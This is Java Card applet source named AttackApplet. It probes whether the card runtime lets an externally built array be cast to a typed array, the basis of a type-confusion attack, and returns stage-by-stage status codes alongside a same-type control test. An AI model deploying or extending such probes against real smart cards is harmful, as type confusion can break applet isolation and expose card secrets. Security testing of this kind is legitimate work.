package rtkattack;

import javacard.framework.APDU;
import javacard.framework.Applet;
import javacard.framework.ISOException;
import javacard.framework.Util;
import rtklib.ArrayFactory;

public final class AttackApplet extends Applet {
  private U stored;

  private AttackApplet() { register(); }
  public static void install(byte[] buffer, short offset, byte length) { new AttackApplet(); }

  private short probe() {
    short stage = 1;
    try {
      Object raw = ArrayFactory.create();
      if (raw == null) return (short) 0x6E01;
      stage = 2;
      U[] typed = (U[]) raw;
      stage = 3;
      stored = new U();
      stage = 4;
      typed[0] = stored;
      stage = 5;
      U loaded = typed[0];
      if (loaded != stored) return (short) 0x6E02;
      stage = 6;
      return loaded instanceof U ? (short) 0xC303 : (short) 0x6E03;
    } catch (ClassCastException rejected) {
      return (short) (0x4C00 + stage);
    } catch (ArrayStoreException rejected) {
      return (short) (0xA500 + stage);
    } catch (SecurityException rejected) {
      return (short) (0x5E00 + stage);
    }
  }

  private short sameTypeControl() {
    try {
      U[] legitimate = new U[1];
      U value = new U();
      value.writeIndependent((short) 0x1112);
      legitimate[0] = value;
      if (legitimate[0] == value && legitimate[0].readIndependent() == (short) 0x1112) {
        return (short) 0xC103;
      }
      return (short) 0x6E20;
    } catch (ClassCastException rejected) {
      return (short) 0x4C20;
    } catch (ArrayStoreException rejected) {
      return (short) 0xA520;
    }
  }

  public void process(APDU apdu) {
    byte[] buffer = apdu.getBuffer();
    if (buffer[0] == 0 && buffer[1] == (byte) 0xA4) return;
    short result;
    if (buffer[1] == 0x30) {
      result = probe();
    } else if (buffer[1] == 0x31) {
      result = stored == null ? (short) 0x6E04 : stored.readIndependent();
    } else if (buffer[1] == 0x32) {
      result = sameTypeControl();
    } else {
      ISOException.throwIt((short) 0x6D00);
      return;
    }
    Util.setShort(buffer, (short) 0, result);
    apdu.setOutgoingAndSend((short) 0, (short) 2);
  }
}
